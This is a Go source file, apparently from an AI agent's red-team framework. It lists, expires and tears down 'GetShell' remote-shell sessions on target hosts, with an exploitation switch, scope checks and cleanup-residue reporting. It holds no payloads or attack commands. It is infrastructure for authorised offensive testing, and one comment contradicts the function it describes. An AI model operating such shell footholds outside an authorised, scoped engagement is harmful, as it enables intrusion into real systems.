	settler := redteamSettler{handle: handle, store: t.ts, origin: t.worker, rec: rec, intent: redteamIntent(ctx)}
	result := settler.settle(ctx, sess, doCleanup)
	note := result.Note
	if result.Warning != "" {
		note = joinNoteParts(note, result.Warning)
	}
	return &getshellCloseOutput{
		SessionID: sess.ID, State: result.State, Cleaned: result.Cleaned,
		Reason: result.Reason, ExchangeIDs: result.ExchangeIDs, Note: note,
	}, nil
}

func defaultJSONObject(raw json.RawMessage) []byte {
	if len(raw) == 0 || !json.Valid(raw) {
		return []byte(`{}`)
	}
	return raw
}

// --- getshell_list ---

type getshellListInput struct {
	States []string `json:"states"`
}

type getshellListOutput struct {
	Sessions []map[string]any `json:"sessions"`
	Note     string           `json:"note,omitempty"`
}

func (t *ToolSet) getshellListTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellList,
		Description: "List this task's GetShell sessions: id, kind, host, state, verified_at, expires_at and last_used_at. " +
			"Read-only: it sends no request and returns no token, command text or response body.",
		Schema: obj(map[string]any{
			"states": map[string]any{"type": "array", "items": map[string]any{"type": "string",
				"enum": []any{db.RedteamStateActive, db.RedteamStateStale, db.RedteamStateClosed, db.RedteamStateCleanupFailed}}},
		}),
		ReadOnly: func(json.RawMessage) bool { return true },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			if !RedteamEnabledFrom(ctx) {
				return actool.Errorf(toolGetShellList + " refused: the red-team exploitation switch is off"), nil
			}
			var in getshellListInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellList + " input"), nil
			}
			if t == nil || t.ts == nil {
				return actool.Errorf(toolGetShellList + ": this run has no exploration graph"), nil
			}
			sessions, err := t.ts.RedteamSessions(ctx, in.States, 50)
			if err != nil {
				return actool.Errorf(toolGetShellList + ": " + err.Error()), nil
			}
			out := &getshellListOutput{Sessions: []map[string]any{}}
			for _, sess := range sessions {
				out.Sessions = append(out.Sessions, getshellSessionSummary(sess))
			}
			if len(out.Sessions) == 0 {
				out.Note = "no GetShell session of this task matches"
			}
			b, _ := json.Marshal(out)
			return actool.Text(string(b)), nil
		},
	})
}

func getshellSessionSummary(sess *db.RedteamSession) map[string]any {
	entry := map[string]any{
		"id": sess.ID, "kind": sess.Kind, "state": sess.State, "host": sess.Host,
		"expires_at": redteamNowRFC3339(sess.ExpiresAt),
	}
	if sess.VerifiedAt != nil {
		entry["verified_at"] = redteamNowRFC3339(*sess.VerifiedAt)
	}
	if sess.LastUsedAt != nil {
		entry["last_used_at"] = redteamNowRFC3339(*sess.LastUsedAt)
	}
	if sess.IntentID > 0 {
		entry["intent_id"] = sess.IntentID
	}
	return entry
}

// --- session expiry and task lifecycle ---

// RedteamStaleSessionsOnStartup marks every active session stale. Called once at
// startup: a restart never resumes a foothold, whether or not the lease has
// expired. Stale sessions can still be closed and cleaned.
func RedteamStaleSessionsOnStartup(ctx context.Context, handle *db.DB) (int64, error) {
	if handle == nil {
		return 0, errors.New("database unavailable")
	}
	return handle.RedteamStaleAllActiveSessions(ctx)
}

// RedteamStaleTaskSessions marks a task's active sessions stale, so a resumed task
// opens a fresh foothold instead of reusing the previous run's state.
func RedteamStaleTaskSessions(ctx context.Context, handle *db.DB, taskID string) (int64, error) {
	if handle == nil {
		return 0, errors.New("database unavailable")
	}
	return handle.RedteamStaleTaskSessions(ctx, taskID)
}

// RedteamSessionsForTask lists a task's sessions; used by the task lifecycle
// hooks in the server package.
func RedteamSessionsForTask(ctx context.Context, handle *db.DB, taskID string, states []string) ([]*db.RedteamSession, error) {
	if handle == nil {
		return nil, errors.New("database unavailable")
	}
	return handle.RedteamSessionsByTask(ctx, taskID, states, 200)
}

// RedteamSettleTask settles every active session of a task: it tries the real
// teardown when the caller can provide the task's scope context and evidence
// store, and otherwise records cleanup_failed with a residue note. It is used
// by the task lifecycle and by the switch-off path, and it never depends on the
// exploitation switch being on: a session that exists must be settled.
//
// ctx must carry the task's sandbox run info (scope + egress policy) and, when
// available, a recorder (WithWireRecorder). store may be nil.
func RedteamSettleTask(ctx context.Context, handle *db.DB, store WireRecorder, taskID string, timeout time.Duration) (closed, failed int, note string) {
	if handle == nil {
		return 0, 0, ""
	}
	// The listing gets its own budget: a settlement deadline that has already passed
	// must still produce the list of sessions it is going to report as unsettled.
	listCtx, cancelList := context.WithTimeout(context.WithoutCancel(ctx), 5*time.Second)
	sessions, err := RedteamSessionsForTask(listCtx, handle, taskID, []string{db.RedteamStateActive})
	cancelList()
	if err != nil {
		return 0, 0, "the task's GetShell sessions could not be read: " + err.Error()
	}
	settleCtx, cancel := context.WithTimeout(context.WithoutCancel(ctx), timeout)
	defer cancel()
	var residue []string
	for i, sess := range sessions {
		if settleCtx.Err() != nil {
			// Out of time: every session that was not settled is reported, not just the
			// one the loop stopped on, and each one leaves a row-level trail.
			for _, rest := range sessions[i:] {
				failed++
				reason := "settlement ran out of time"
				if err := markRedteamSessionCleanupFailed(handle, rest.ID, reason); err != nil {
					reason += " (and its state could not be recorded: " + err.Error() + ")"
				}
				residue = append(residue, fmt.Sprintf("session %d (%s on %s) was not settled: %s", rest.ID, rest.Kind, rest.Host, reason))
			}
			break
		}
		settler := redteamSettler{
			handle: handle,
			store:  handle.Exploration(sess.ExplorationID),
			origin: "system",
			rec:    store,
		}
		result := settler.settle(settleCtx, sess, true)
		if result.Warning != "" {
			// A settlement that could not record itself is a residue the operator has to
			// see, even when the session itself ended closed.
			residue = append(residue, fmt.Sprintf("session %d (%s on %s): %s", sess.ID, sess.Kind, sess.Host, result.Warning))
		}
		if result.State == db.RedteamStateClosed {
			closed++
			continue
		}
		failed++
		residue = append(residue, fmt.Sprintf("session %d (%s on %s): %s", sess.ID, sess.Kind, sess.Host, firstNonEmpty(result.Reason, "the teardown did not complete")))
	}
	if len(residue) > 0 {
		note = "getshell residue: " + strings.Join(residue, "; ")
	}
	return closed, failed, note
}

// markRedteamSessionCleanupFailed records a session that could not be settled in
// time, so the row says so instead of staying silently active.
func markRedteamSessionCleanupFailed(handle *db.DB, sessionID int64, reason string) error {
	payload, _ := json.Marshal(map[string]any{"cleaned": false, "reason": reason})
	ctx, cancel := redteamStateCtx()
	defer cancel()
	return handle.SetRedteamSessionState(ctx, sessionID, db.RedteamStateCleanupFailed, payload)
}

func firstNonEmpty(values ...string) string {
	for _, v := range values {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

// redteamSessionInScope reports whether a session's URL is outside the current
// task scope. It is used by the goal gate, which must not credit a foothold on a
// host the task no longer covers.
func redteamSessionInScope(ctx context.Context, rawURL string) bool {
	if strings.TrimSpace(rawURL) == "" {
		return false
	}
	return intercept.GateRenderedURL(ctx, "prove_goal", rawURL).Code == ""
}
